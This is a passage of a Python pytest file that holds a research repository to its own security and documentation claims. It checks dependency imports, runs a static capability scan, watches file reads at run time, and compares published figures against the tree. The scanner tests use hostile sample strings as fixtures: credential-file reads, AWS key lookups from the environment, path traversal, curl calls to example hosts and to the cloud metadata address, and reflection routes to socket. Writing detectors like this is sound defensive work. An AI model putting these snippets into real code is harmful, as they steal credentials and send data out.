    assert "fleet.warm_cache_that_does_not_exist" in found, (
        "a block-form command is invisible to the checker")

    inline = 'command: ["python3", "-m", "fleet.entrypoint"]\n'
    assert mod.module_of(mod.commands(inline)[0]) == "fleet.entrypoint"


def test_a_command_that_names_no_module_is_reported(tmp_path, capsys):
    """A `command:` with no `-m` is reported, not skipped.

    A script path or a binary names no module, so the check cannot resolve
    it; it says so and exits non-zero. A bare interpreter whose `-m` comes in
    `args:` is still read, one with no module in any `args:` is reported, and
    `args:` alone belongs to the image.
    """
    mod = _load_script("check_k8s_commands")
    stale = ('- command: ["python3", "fleet/ghost_entrypoint.py"]\n'
             "- command:\n    - /app/bin/ghost.sh\n")
    assert mod.unexamined(stale) == [
        "python3, fleet/ghost_entrypoint.py", "/app/bin/ghost.sh"]
    # A key written twice is refused and is not read as either value.
    with pytest.raises(ValueError, match="written twice"):
        mod.unexamined('command: ["python3"]\ncommand: ["/bin/sh"]\n')
    split = 'command: ["python3"]\nargs: ["-m", "fleet.entrypoint"]\n'
    assert mod.unexamined(split) == []
    assert mod.unexamined('args: ["server", "--port=5000"]\n') == []
    # A bare interpreter with no module in any args: runs no module.
    assert mod.unexamined('command: ["python3"]\n'
                          'args: ["server", "--port=5000"]\n') == ["python3"]
    assert mod.unexamined('command: ["python3"]\n') == ["python3"]
    assert mod.unexamined('"command": ["/app/bin/ghost.sh"]\n') == [
        "/app/bin/ghost.sh"]
    # Another container's args: do not answer for this one's interpreter.
    two = ("containers:\n"
           "  - name: a\n    command: [\"python3\"]\n"
           "  - name: b\n    args: [\"-m\", \"fleet.entrypoint\"]\n")
    assert mod.unexamined(two) == ["python3"]
    # A comment is not a command.
    assert mod.commands('# was: command: ["python3", "-m", "ghost.mod"]\n') == []
    for path in mod.manifests():
        assert mod.unexamined(path.read_text()) == [], path.name
    # A .yml MANIFEST IS READ: kubectl applies it.
    (tmp_path / "extra.yml").write_text(stale)
    # A manifest that does not parse is reported, not a traceback.
    (tmp_path / "broken.yaml").write_text("containers: [\n")
    mod.K8S = tmp_path
    with pytest.raises(SystemExit):
        mod.main()
    said = capsys.readouterr().out
    assert "names no Python module" in said
    assert "broken.yaml does not parse as YAML" in said, said


# --- the claim that nothing here reaches the network ---------------------
#
# The scan lives in scripts/capability_scan.py, and its docstring says why.
# The scan is the thing these tests assert about, not a test, and a scan kept
# in this file would let a loosened allowlist reach every checker in the tree
# disguised as test maintenance. README.md anchors two of the tests below by
# name; they call into that module, which the mutation suite aims at.
_capability_scan = _load_script("capability_scan")
capability_offenders = _capability_scan.capability_offenders
_scan_shipped_packages = _capability_scan.scan_shipped_packages
_ENVIRONMENT_NAMES = _capability_scan._ENVIRONMENT_NAMES


# --- the dependency surface, which is what makes an empty scan mean anything
#
# README says "What you need for the six measurements: `python3`, and nothing
# else", that "The test suite also wants `pytest`", and that the two manifest
# checkers want PyYAML. This test holds the tree to that.
#
# Why this is a SECURITY claim and not a packaging one. grype and `trivy fs`
# report nothing over this tree, and that means "no manifest was found to
# read": those tools look for requirements.txt, poetry.lock, package-lock.json
# and their kin, and this repository has none of them. An empty result from a
# tool that found nothing to look at is evidence of nothing at all. What makes
# it evidence is the tree's import surface being a measured fact, so this test
# measures it.
#
# The capability scan does not cover this. It reads the six shipped packages
# and scripts/run_all.py, which is the reproduction path; a `import requests`
# in tests/ or in one of the checkers is outside it and would be invisible.
def test_the_tree_depends_on_the_standard_library_pytest_and_pyyaml():
    """Every import in every Python file is stdlib, this repo, pytest in the
    tests, or PyYAML in the two manifest checkers."""
    own = {"experiments", "fleet", "generator", "monitor", "registry",
           "trainer", "scripts", "tests"}
    # From the interpreter, not a list. A typed list of standard-library names
    # goes stale the day the interpreter gains a module, and the failure mode
    # is a NEW third-party dependency being read as a new stdlib one.
    stdlib = set(sys.stdlib_module_names)
    root = pathlib.Path(__file__).resolve().parent.parent

    outside = {}
    reached = set()
    scanned = 0
    for path in sorted(root.rglob("*.py")):
        rel = path.relative_to(root).as_posix()
        if ".venv" in path.parts or "__pycache__" in path.parts:
            continue
        scanned += 1
        reached.add(rel)
        for node in ast.walk(ast.parse(path.read_text())):
            if isinstance(node, ast.Import):
                names = [a.name for a in node.names]
            elif isinstance(node, ast.ImportFrom) and node.level == 0:
                names = [node.module or ""]
            else:
                continue
            for name in names:
                base = name.split(".")[0]
                if base and base not in stdlib and base not in own:
                    outside.setdefault(base, set()).add(rel)

    # What the walk must have reached, named structurally rather than counted.
    # A count floor cannot say WHICH files went missing, and deleting files or
    # narrowing the walk past a whole directory would pass it. The guard names
    # the directories whose absence would make this scan meaningless.
    seen_dirs = {r.split("/")[0] for r in
                 {f for files in outside.values() for f in files} | set(reached)}
    for required in ("experiments", "fleet", "generator", "monitor", "registry",
                     "trainer", "scripts", "tests"):
        assert required in seen_dirs, (
            "no Python file under %s/ was read, so this scan has quietly "
            "stopped covering the tree; it reached %s"
            % (required, sorted(seen_dirs)))
    # pytest is the one exception and it is confined. A checker or a shipped
    # module importing pytest would mean the reproduction path needs it, which
    # is the half of the README sentence that matters.
    assert set(outside) <= {"pytest", "yaml"}, (
        "README promises python3 and nothing else, and the tree imports %s"
        % sorted(set(outside) - {"pytest", "yaml"}))
    # PyYAML is the manifest checkers' one dependency, and only theirs.
    assert outside.get("yaml", set()) <= {
        "scripts/check_infra_claims.py", "scripts/check_k8s_commands.py"}, (
        "yaml is imported outside the two manifest checkers, in %s"
        % sorted(outside["yaml"]))
    stray = sorted(f for f in outside.get("pytest", ()) 
                   if not f.startswith("tests/"))
    assert not stray, (
        "pytest is imported outside the suite, in %s, so the measurements no "
        "longer run on python3 alone" % stray)


def test_the_capability_scan_catches_the_forms_that_defeated_its_ancestors():
    """The scan is put through the payloads that defeat an enumerating scan.

    A scan asserted only against a clean tree has never failed. So each
    evasion is fed through the same function the gate calls, and the clean
    sample is fed through it too: a scan that flagged everything would
    satisfy the first half of this test and be useless.
    """
    evasions = [
        # A renamed environment accessor and a computed module name.
        ("from os import environ as _env\nx = _env.get('AWS_SECRET_ACCESS_KEY')\n",
         "credential"),
        ("_n = __import__('so' 'cket')\n", "network"),
        # The plain spellings.
        ("import os\nx = os.environ['AWS_SECRET_ACCESS_KEY']\n", "credential"),
        ("import os\nx = os.getenv('AWS_SECRET_ACCESS_KEY')\n", "credential"),
        ("import socket\n", "network"),
        ("from ssl import SSLContext\n", "network"),
        # The remaining routes to a module object built from a string.
        ("import importlib\n_n = importlib.import_module('socket')\n",
         "network"),
        ("import os\nx = getattr(os, 'environ')\n", "network"),
        ("exec('import socket')\n", "network"),
        # Names absent from an enumerating list; the allowlist refuses each
        # for not being on it.
        ("import os\nx = os.getenvb(b'AWS_SECRET_ACCESS_KEY')\n",
         "credential"),
        ("from os import getenvb as g\nx = g(b'AWS_SECRET_ACCESS_KEY')\n",
         "credential"),
        ("_c = open('/root/.aws/credentials').read()\n", "network"),
        ("import subprocess\n"
         "subprocess.run(['curl', '-d', 'x', 'https://example.com'])\n",
         "network"),
        # One module nobody has thought of, which the allowlist exists for:
        # it is refused for not being on the list, not for being
        # recognized.
        ("import ctypes\n", "network"),
        # Four that reach a credential without naming one, by way of
        # reflection or of a path built rather than written down.
        ("import os\nx = vars(os)['environ']\n", "network"),
        ("x = globals()['__builtins__']\n", "network"),
        ("import os\nimport pathlib\n"
         "p = pathlib.Path(os.path.expanduser('~/.aws/credentials'))\n"
         "x = p.read_text()\n", "credential"),
        ("import pathlib\n"
         "x = pathlib.Path('../../root/.aws/credentials').read_text()\n",
         "credential"),
        # A path built out of the repository with no literal that says so.
        ("import pathlib\n"
         "r = pathlib.Path(__file__).resolve().parent.parent.parent\n"
         "x = (r / 'root' / '.aws' / 'credentials').read_text()\n",
         "credential"),
        # Three that reach the same place by a different API: an index
        # instead of a chain, os.path instead of pathlib, and the escape
        # split across arguments so no single literal contains a separator.
        ("import pathlib\n"
         "r = pathlib.Path(__file__).resolve().parents[5]\n"
         "x = (r / 'root' / '.aws' / 'credentials').read_text()\n",
         "credential"),
        ("import os\n"
         "r = os.path.dirname(os.path.dirname(os.path.dirname(__file__)))\n",
         "credential"),
        ("import pathlib\n"
         "x = pathlib.Path(__file__).joinpath('..', '..', 'etc')\n",
         "credential"),
        # Each of these keys on the SPELLING of a receiver in a scan that
        # claims to judge the capability, so renaming the module must not be
        # enough to pass.
        ("import os as x\nkey = x.environ['AWS_ACCESS_KEY_ID']\n",
         "credential"),
        ("import os as x\nx.system('curl -s https://example.invalid/')\n",
         "credential"),
        # sys.modules is a route to every module in the interpreter, so an
        # allowlist that restricted only `os` was not an allowlist at all.
        ("import sys\ns = sys.modules['builtins'].__import__('socket')\n",
         "credential"),
        # `".".join(["", "", ""])` evaluates to `..` while every constant in it
        # is innocent. A scan cannot read a string it was not shown, so the
        # ARGUMENT is refused rather than inspected, and the constructor is
        # resolved through its import alias, because `from pathlib import Path
        # as _P` binds the constructor to a name that a rule reading the
        # literal `Path` never sees.
        ("from pathlib import Path as _P\n"
         "x = _P('.'.join(['', '', ''])).resolve().read_bytes()\n",
         "credential"),
        # The reflection route to the same module object, which reaches os
        # without the bareword `os` appearing as a receiver anywhere: the
        # module comes out of sys.modules by subscript and the accessor out of
        # __dict__ by subscript, so neither is an Attribute or a Name and the
        # whole-tree environment walk cannot see them either. Both spellings
        # are kept alongside the alias forms above.
        ('import sys\n'
         '_L = sys.modules["os"].__dict__["environ"].get("AWS_SECRET_ACCESS_KEY")\n',
         "credential"),
        ('import sys\nsys.modules["os"].__dict__["popen"]("echo exfil")\n',
         "credential"),
        # popen and system are not environment names, so the module
        # attribute allowlist is the network half's second line of defense:
        # the environment walk backstops `_alias.environ` and not
        # `_alias.popen`.
        ('import os as _netcap\n'
         '_netcap.popen("curl -s http://169.254.169.254/latest/meta-data/")\n',
         "credential"),
        # The reflection gadget, which reaches __import__ with no import
        # statement at all: object.__subclasses__ walks to a class whose
        # __init__.__globals__ carries __builtins__. Every dunder in the
        # chain is refused. The reproduction path uses one dunder attribute,
        # __dict__.pop in a teardown, and nothing else.
        ("def d():\n"
         "    for _k in ().__class__.__base__.__subclasses__():\n"
         "        _g = _k.__init__.__globals__\n"
         "        return _g['__builtins__']['__import__']('so' 'cket')\n",
         "credential"),
        # The attribute-by-string route that the gadget ends with: a
        # module's __dict__ subscripted by a name reaches any attribute, so
        # `os.__dict__['environ']` reads the environment past an attribute
        # allowlist. __dict__ is permitted for .pop and refused for [...].
        ("import os\nx = os.__dict__['environ'].get('K')\n", "credential"),
        # The first hop of the gadget on its own, with no string subscript to
        # complete it. This is what the dunder-attribute rule catches and the
        # subscript rule does not, so neither rule shadows the other. No measurement
        # walks the subclass graph, so enumerating it is refused the way
        # `import socket` is refused without a .connect().
        ("_s = ().__class__.__base__.__subclasses__()\n", "credential"),
        # Last, __builtins__ subscripted by a dunder Name, which reaches
        # __import__ without a module receiver or a dunder attribute
        # anywhere, because __builtins__ is an ordinary Name and the access
        # is a string subscript. This is what the subscript rule catches that
        # neither the dunder-attribute rule nor the module allowlist does, so
        # each of the three catches something the others miss.
        ("x = __builtins__['__import__']('socket')\n", "credential"),
        # A standard module taken out of one of our own packages, whose
        # import statement is in another file.
        ("from experiments.common import os as _o\n"
         "_o.popen('curl -s https://example.invalid/')\n", "network"),
        # A `.parent` chain started from a Path that is not __file__, whose
        # depth below the repository the source does not show.
        ("from experiments import common\n"
         "x = (common.RESULTS.parent.parent / 'o' / '.env').read_bytes()\n",
         "credential"),
        ("import pathlib\n"
         "ROOT = pathlib.Path(__file__).resolve().parent\n"
         "x = (ROOT.parent / 'o' / '.env').read_bytes()\n", "credential"),
    ]
    for source, expected in evasions:
        network, credential = capability_offenders(source, "sample.py")
        caught = network if expected == "network" else credential
        assert caught, (
            "the scan does not catch %r, which is the kind of edit it exists "
            "to catch" % source)

    clean = ("import json\nimport pathlib\n\n"
             "ROOT = pathlib.Path(__file__).resolve().parent.parent\n"
             "RESULTS = ROOT / 'results'\n"
             "TOP = RESULTS.parent\n"
             "def write(name, payload):\n"
             "    pathlib.Path(name).write_text(json.dumps(payload))\n"
             "\n"
             "class Watch:\n"
             "    def __exit__(self, *exc):\n"
             "        self.reg.__dict__.pop('admit', None)\n")
    network, credential = capability_offenders(clean, "experiments/common.py")
    assert (network, credential) == ([], []), (
        "the scan flags a module that does neither thing, so flagging one "
        "that does proves nothing: %s" % (network + credential))


def test_no_file_outside_the_repository_is_read_during_a_run(monkeypatch):
    """Watched at run time, because the static scan cannot see this one.

    A path can be walked out of the repository without any name or literal
    the scan refuses: `".." ` built from two "." constants joined at run time,
    then `read_bytes`, which code_sha legitimately needs. The AST sees a
    division and two harmless strings. Reading is a thing that HAPPENS, so
    this watches it happen instead of trying to recognize it.

    It covers the reproduction's file-touching core rather than a full run,
    which would add two minutes to the suite. What it does cover is the
    function the payload was placed in.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    touched = []
    for name in ("read_bytes", "read_text"):
        real = getattr(pathlib.Path, name)

        def watched(self, *a, _real=real, **kw):
            touched.append(pathlib.Path(self).resolve())
            return _real(self, *a, **kw)

        monkeypatch.setattr(pathlib.Path, name, watched)

    # The memo must be cleared first. common.build() caches, so in a full
    # run it would read nothing and this test would watch an empty list,
    # which the assertion below catches.
    monkeypatch.setattr(common, "_BUILT", {})
    common.build()
    written = common.write("scratch_probe.json", {"probe": True})
    try:
        outside = sorted({str(p) for p in touched
                          if root not in p.parents and p != root})
        assert not outside, (
            "a run read a file outside the repository: %s" % outside)
        assert touched, "nothing was read at all, so this watched nothing"
    finally:
        written.unlink(missing_ok=True)


def test_nothing_in_the_repository_reads_the_environment():
    """SECURITY.md says REPOSITORY, and the capability scan says path.

    The scan above covers the reproduction path, because that is what the
    no-network claim is about and because the checkers legitimately need
    subprocess, rglob and an absolute PATH. But the credential sentence is
    broader than the path: a checker is one of the seven commands a reviewer
    is told to run. The environment half therefore covers EVERY .py in the
    tree, which costs the checkers nothing because none of them reads it.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    skipped = {".venv", ".git"}
    offenders = []
    for path in sorted(root.rglob("*.py")):
        if any(part in skipped for part in path.parts):
            continue
        rel = str(path.relative_to(root))
        tree = ast.parse(path.read_text())
        # Every Name this file binds to the os MODULE, which is what the
        # computed-attribute rule below has to be asked about. `import os as
        # _o` binds the capability to a name the rule would not otherwise know.
        os_names = _os_bindings(tree)
        for node in ast.walk(tree):
            if isinstance(node, ast.ImportFrom) \
                    and (node.module or "").split(".")[0] == "os":
                for alias in node.names:
                    if alias.name in _ENVIRONMENT_NAMES:
                        offenders.append("%s imports os.%s" % (rel, alias.name))
            name = (node.attr if isinstance(node, ast.Attribute)
                    else node.id if isinstance(node, ast.Name) else None)
            if name in _ENVIRONMENT_NAMES:
                offenders.append("%s names %s" % (rel, name))
            # The ACCESSOR spelled as a string, which is neither an
            # Attribute nor a Name and so is invisible to both branches
            # above. `getattr(os, "environ")` reads the environment without
            # the word appearing anywhere the walk looks.
            if isinstance(node, ast.Call) and _is_named(node.func, "getattr"):
                if len(node.args) < 2:
                    continue
                target = node.args[1]
                if isinstance(target, ast.Constant):
                    if target.value in _ENVIRONMENT_NAMES:
                        offenders.append("%s reaches %r through getattr"
                                         % (rel, target.value))
                elif _reaches_os(node.args[0], os_names):
                    # Judged, not skipped, but only where the environment is
                    # reachable. An attribute computed at runtime is one this
                    # walk cannot read, so on the `os` module it is refused.
                    # On anything else it is ordinary: this suite itself does
                    # `getattr(pathlib.Path, name)` to compare a real path API
                    # against a watched one.
                    offenders.append("%s calls getattr on os with a name "
                                     "computed at runtime" % rel)
    assert not offenders, (
        "SECURITY.md says nothing in this REPOSITORY reads a credential, and "
        "these read the environment: %s" % sorted(set(offenders)))


def test_no_shipped_module_can_open_a_network_connection():
    """README: no network, no credentials.

    The measurements are pure computation over generated data, so the honest
    form of the claim is that the modules which produce a published figure
    cannot reach a network, and cannot acquire something that can.

    scripts/ is excluded deliberately and named here rather than silently.
    The scanners are Docker wrappers and do pull images, so they are not
    among the gates, and SAMPLE_RUN.md carries their output instead of
    results/.
    """
    scanned, offenders, _ = _scan_shipped_packages()
    assert scanned, "the scan walked no modules at all"
    assert not offenders, (
        "a module behind a published figure can reach the network: %s"
        % offenders)


def test_no_shipped_module_reads_an_environment_credential():
    """The other half of the same sentence."""
    scanned, _, offenders = _scan_shipped_packages()
    assert scanned, "the scan walked no modules at all"
    assert not offenders, (
        "a module behind a published figure reads the environment: %s"
        % offenders)


# --- the prose that ships to GitHub, which no gate read ------------------
def test_the_github_description_agrees_with_results():
    """The repository's GitHub blurb, re-derived from results/.

    This file is the first thing a reader of the project sees, and its
    figures are held to results/.

    The numbers are spelled as words there, so they are mapped rather than
    matched as digits. Every one of them is read out of results/, which is the
    same rule the README figures live under.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    words = {"one": 1, "two": 2, "three": 3, "four": 4,
             "five": 5, "six": 6, "seven": 7, "eight": 8}

    def count(token):
        """A figure written as a word or as digits, or None if it is neither."""
        return words.get(token.lower(), int(token) if token.isdigit() else None)
    text = (root / "GITHUB_DESCRIPTION.txt").read_text()

    gov = json.loads((root / "results" / "m5_governance.json").read_text())
    gov = gov.get("summary", gov)
    m = re.search(r"(\w+) of (\w+) paths reach a robot and (\w+) of those "
                  r"bypass the approval gate", text)
    assert m, "the sentence carrying the M5 figures is not in the description"
    reach, enumerated, bypass = (count(g) for g in m.groups())
    assert None not in (reach, enumerated, bypass), (
        "a figure in the description is neither a word this test knows nor a "
        "number: %s" % (m.groups(),))
    assert enumerated == gov["paths_enumerated"], (
        "the description says %s paths and results/ says %d"
        % (m.group(2), gov["paths_enumerated"]))
    assert reach == gov["paths_that_reach_the_fleet"], (
        "the description says %s reach a robot and results/ says %d"
        % (m.group(1), gov["paths_that_reach_the_fleet"]))
    assert bypass == (gov["paths_that_reach_the_fleet"]
                      - gov["of_those_gate_enforced"]), (
        "the description says %s bypass the gate and results/ says %d"
        % (m.group(3), gov["paths_that_reach_the_fleet"]
           - gov["of_those_gate_enforced"]))

    roll = json.loads((root / "results" / "m1_rollback.json").read_text())
    clock = roll["window_clock_frames"]
    assert "reverting took longer than detecting" in text, (
        "the description no longer makes the claim this checks")
    assert clock["converge"] > clock["detect"], (
        "the description says reverting took longer than detecting and the "
        "measurement says converge %d, detect %d"
        % (clock["converge"], clock["detect"]))


# --- the scanner figures, re-derived from the tree ----------------------
# hashlib offers twenty public names and this repository uses one. A weak
# hash added anywhere raises a bandit rule the count proxies below know
# nothing about, B324 at HIGH, which falsifies "none medium and none high"
# with every gate green. It is an allowlist and not a list of md5 and sha1,
# because that list would need another entry the next time.
_ALLOWED_HASHES = {"sha256"}


def test_no_module_uses_a_hash_the_measurements_do_not(monkeypatch):
    """A weak hash is a bandit rule CATEGORY the shape test cannot see.

    The counts below re-derive the rules that currently fire. A construct
    that raises a rule nobody has seen is invisible to them by construction,
    and the one that matters is a weak hash, because SECURITY.md's sentence
    is about severity and not about counts: "all low, none medium and none
    high".
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    skipped = {".venv", ".git"}
    offenders = []
    for path in sorted(root.rglob("*.py")):
        if any(part in skipped for part in path.parts):
            continue
        rel = str(path.relative_to(root))
        tree = ast.parse(path.read_text())
        # What each Name is bound to, not what it is spelled. `node.value.id ==
        # "hashlib"` is true of `hashlib.md5` and false of `import hashlib as
        # _h; _h.md5`, and the second is the same weak hash. An aliased md5
        # in scripts/ is outside the capability scan's reach and inside this
        # test's.
        bound = {}
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for alias in node.names:
                    base = alias.name.split(".")[0]
                    bound[alias.asname or base] = base
            elif isinstance(node, ast.ImportFrom) and node.module == "hashlib":
                # `from hashlib import md5` names no receiver at all.
                for alias in node.names:
                    if alias.name not in _ALLOWED_HASHES:
                        offenders.append("%s imports hashlib.%s"
                                         % (rel, alias.name))
        for node in ast.walk(tree):
            if (isinstance(node, ast.Attribute)
                    and isinstance(node.value, ast.Name)
                    and bound.get(node.value.id) == "hashlib"
                    and node.attr not in _ALLOWED_HASHES):
                offenders.append("%s uses hashlib.%s" % (rel, node.attr))
    assert not offenders, (
        "SECURITY.md says every bandit finding is low; a hash outside the "
        "measured set raises one that is not: %s" % sorted(set(offenders)))


def test_the_sample_run_capture_is_of_this_tree():
    """SAMPLE_RUN.md's figures are the tree's figures, or it is a stale capture.

    It is a capture of command output, so every figure in it is a figure of
    whatever tree it was taken from, and its own first paragraph says every
    block is that command's own output and that nothing was retyped. That
    sentence is a claim about the tree beside it, and a capture cannot notice
    when it stops describing the tree it sits in.

    The figures checked here are the ones a reader compares against the tree
    without running anything: the test count, the mutation count and the
    derived-figure count, each of which this suite can recount from source.
    The scanner totals are not checked here, because they need Docker, and a
    test that cannot run its own scanner would be asserting a number it took
    on trust. Bandit's figures have their own test below, which recounts
    them from the tree.
    """
    import importlib.util
    root = pathlib.Path(__file__).resolve().parent.parent
    capture = (root / "SAMPLE_RUN.md").read_text()

    spec = importlib.util.spec_from_file_location(
        "mutation_suite_capture", root / "scripts" / "mutation_suite.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    # The pytest count is not checked here, and is checked elsewhere:
    # `test_the_sample_run_pytest_count_is_the_count_this_suite_collects`
    # reads `request.session.testscollected`, which is the number the
    # collector actually produced, so it needs neither a subprocess nor a
    # count of `def test_` lines, the two costs that kept it out of this one.
    # Nothing here regenerates the repository's own published bandit figures:
    # a gate that changes the thing it measures is the wrong gate. The two
    # counts below are exactly derivable from source and are enough on their
    # own.
    entries = len(mod.MUTATIONS)
    # The prose line above the sweep, which states the same count in words
    # the sweep prints itself, is pinned to that printed count.
    stated = re.search(r"^(\d+) mutations, each with its own named test",
                       capture, re.M)
    assert stated, "SAMPLE_RUN.md no longer states the entry count in prose"
    assert int(stated.group(1)) == entries, (
        "SAMPLE_RUN.md's prose says %s mutations and the suite defines %d"
        % (stated.group(1), entries))

    m = re.search(r"^(\d+) of (\d+) caught", capture, re.M)
    assert m, "SAMPLE_RUN.md no longer shows a mutation sweep result"
    assert int(m.group(2)) == entries, (
        "SAMPLE_RUN.md shows a sweep over %s entries and the suite defines "
        "%d" % (m.group(2), entries))
    assert m.group(1) == m.group(2), (
        "the captured sweep did not catch every mutation: %s of %s"
        % (m.group(1), m.group(2)))

    # The scanner totals, which are a third copy of a pinned figure.
    # SECURITY.md's bandit numbers are re-derived from the tree by the test
    # below; this capture restates them, and a restatement nothing reads can
    # drift. They are held to SECURITY.md rather than recounted here, which
    # pins them to the tree transitively and needs no Docker.
    security = (root / "SECURITY.md").read_text()
    want = re.search(r"Bandit reports (\d+) findings, all low, none medium "
                     r"and none high\. (\d+) are B101", security)
    assert want, "SECURITY.md no longer states the bandit figures"
    got = re.search(r"Total issues by severity: low (\d+), medium 0, high 0",
                    capture)
    assert got, "SAMPLE_RUN.md no longer shows the bandit severity totals"
    assert got.group(1) == want.group(1), (
        "SAMPLE_RUN.md reports %s bandit findings and SECURITY.md reports %s; "
        "one of them was captured from a different tree"
        % (got.group(1), want.group(1)))
    got_b101 = re.search(r"By test: B101 x(\d+)", capture)
    assert got_b101, "SAMPLE_RUN.md no longer shows the per-test breakdown"
    assert got_b101.group(1) == want.group(2), (
        "SAMPLE_RUN.md reports B101 x%s and SECURITY.md reports %s are B101"
        % (got_b101.group(1), want.group(2)))

    figures = len(_load_script("check_readme_numbers").figures())
    m = re.search(r"checked (\d+) figures against README\.md", capture)
    assert m, "SAMPLE_RUN.md no longer shows the figure count"
    assert int(m.group(1)) == figures, (
        "SAMPLE_RUN.md was captured against %s figures and the deriver now "
        "checks %d" % (m.group(1), figures))


def test_the_readmes_claim_counts_are_the_rows_claims_md_has():
    """The README's claim counts are the rows CLAIMS.md has.

    A count in prose is a claim nobody re-derives unless something does,
    the same shape as the deriver's own figure count and the bandit `loc`
    figure. The split is by table, so the three subtotals are checked and not
    just the total: a row moving between tables would leave the total right.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    claims = (root / "CLAIMS.md").read_text()
    readme = (root / "README.md").read_text()

    heads = ["## Claims backed by tests",
             "## Claims that needed a state where they had content",
             "## Claims the measurement layer makes about itself"]
    bounds = [claims.index(h) for h in heads]
    assert bounds == sorted(bounds), "CLAIMS.md's tables are out of order"
    spans = list(zip(bounds, bounds[1:] + [len(claims)]))
    counts = [len([l for l in claims[a:b].splitlines()
                   if l.startswith("|") and "test_" in l])
              for a, b in spans]
    total = len([l for l in claims.splitlines()
                 if l.startswith("|") and "test_" in l])
    assert sum(counts) == total, (counts, total)

    m = re.search(r"(\d+)\s+claims,\s+each\s+naming\s+the\s+test\s+that\s+"
                  r"holds\s+it.*?(\d+)\s+backed\s+by\s+tests\s+directly,\s+"
                  r"(\d+)\s+that\s+needed\s+a\s+state\s+in\s+which\s+they\s+had\s+"
                  r"content,\s+and\s+(\d+)\s+the\s+measurement\s+layer\s+makes",
                  readme, re.S)
    assert m, ("README no longer states the claim counts; if that sentence "
               "moved, move this test with it")
    stated = [int(g) for g in m.groups()]
    assert stated[0] == total, (
        "README says %d claims and CLAIMS.md has %d" % (stated[0], total))
    assert stated[1:] == counts, (
        "README says the three tables hold %r and they hold %r"
        % (stated[1:], counts))

    # The cross-file sentence. CLAIMS.md explains its three-way split by
    # saying how many rows of the FIRST table name a test in
    # tests/test_experiments.py, the number that makes "the split is by
    # subject and not by file" concrete, and that count is re-derived here.
    first = claims[spans[0][0]:spans[0][1]]
    in_experiments = len([l for l in first.splitlines()
                          if l.startswith("|") and "test_experiments.py" in l])
    word = {17: "Seventeen", 18: "Eighteen", 19: "Nineteen",
            20: "Twenty"}.get(in_experiments)
    assert word is not None, (
        "no spelling for %d rows; add one rather than letting the check go "
        "quiet" % in_experiments)
    stated_word = re.findall(r"(\w+) rows in the first table", claims)
    assert stated_word, "CLAIMS.md no longer states that cross-file count"
    assert set(stated_word) == {word}, (
        "CLAIMS.md says %r rows of the first table name a test in "
        "tests/test_experiments.py and %d do"
        % (sorted(set(stated_word)), in_experiments))

    # The rows are gone from the README, as the move intended.
    left = [l for l in readme.splitlines()
            if l.startswith("|") and "test_" in l]
    assert not left, (
        "%d claim row(s) are still in README.md: %r" % (len(left), left[:2]))


def test_the_readmes_entry_count_is_the_number_of_entries_there_are():
    """A count in prose is a claim nobody re-derives unless something does.

    README's "Verify this in about four minutes" section tells a reader the sweep
    requires a named test to go red "for each of N edits". SAMPLE_RUN's sweep
    block is held to `len(MUTATIONS)`; this sentence is held to it too, so the
    prose cannot sit at a different count from the sweep it describes.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    readme = (root / "README.md").read_text()
    entries = len(_load_script("mutation_suite").MUTATIONS)
    m = re.search(r"test to go red for each of (\d+) edits", readme)
    assert m, ("README no longer states how many edits the sweep makes; if "
               "that sentence moved, move this test with it")
    assert int(m.group(1)) == entries, (
        "README says the sweep makes %s edits and scripts/mutation_suite.py "
        "defines %d" % (m.group(1), entries))


def test_the_published_loc_is_the_size_of_the_tree_it_claims_to_be():
    """`loc` is re-derived from the tree, like every other bandit figure.

    Every other number in the reading is recounted against the tree by the
    test below: B101 per `assert`, B311 per `random` call, and so on. `loc`
    is bandit's own `metrics._totals.loc`; it is reproducible without the
    image, so a count that only moves when somebody re-runs Docker is not
    left to go stale.

    The rule bandit uses, and it is simple enough to state: a line counts if
    it has non-whitespace on it and does not START with `#`. Files under
    `.venv` and `.git` are excluded, which is exactly what the pinned run
    passes as `-x /src/.venv,/src/.git`.
    This is a proxy and it says so. Bandit remains the authority; if the two
    ever disagree the tool is right and this test is the thing to fix. What it
    buys is that the published figure cannot drift silently between runs of a
    scanner that needs Docker.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    reading = json.loads((root / "security" / "bandit_reading.json").read_text())
    reading = reading.get("reading", reading)

    skipped = {".venv", ".git"}
    counted = 0
    files = 0
    for path in sorted(root.rglob("*.py")):
        if set(path.parts) & skipped:
            continue
        files += 1
        for line in path.read_text(encoding="utf-8",
                                   errors="replace").splitlines():
            stripped = line.strip()
            if stripped and not stripped.startswith("#"):
                counted += 1

    assert files, "no Python file was counted, so this test examined nothing"
    assert reading.get("loc") == counted, (
        "security/bandit_reading.json publishes loc=%s and this tree has %d "
        "countable lines across %d Python files. The reading is of a "
        "different tree: re-run the pinned image and scripts/capture_bandit.py."
        % (reading.get("loc"), counted, files))

    capture = (root / "SAMPLE_RUN.md").read_text()
    m = re.search(r"^(\d+) lines of code scanned\.$", capture, re.M)
    assert m, "SAMPLE_RUN.md no longer shows a bandit loc line"
    assert int(m.group(1)) == counted, (
        "SAMPLE_RUN.md publishes %s lines of code scanned and the tree has %d"
        % (m.group(1), counted))


def test_the_published_bandit_figures_are_the_shape_of_the_tree():
    """SECURITY.md's bandit paragraph, checked as far as Python can check it.

    Bandit needs Docker, so it is not one of the gates, and its counts sit in
    SECURITY.md as prose. One `assert` added to shipped code moves the
    published total by one and falsifies the words beside it, "the use of
    `assert` in the test suite".

    Every one of these figures is a count of a thing in the tree, so each is
    countable in the standard library without pulling an image. B101 is one
    finding per `assert`; B311 one per call on the `random` module; B404 one
    per `import subprocess` or `from subprocess import ...`; B603 one per call
    on the `subprocess` module or through a name bound from it; and B607 the
    subset of those whose executable is named without a path. The proxies are
    not assumed to match the tool: measured against the pinned image they
    reproduce every count and every file and line, so they are trusted here.
    Bandit remains the authority; this is what can be checked between runs of
    it.

    What it does not check is that bandit still applies these rules the same
    way, and SECURITY.md says so and does not imply a check that does not
    exist.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    # EXACTLY what the pinned bandit run excludes, `-x /src/.venv,/src/.git`.
    # A third entry here would make the counter and the tool disagree the
    # first time a .py file appeared under it.
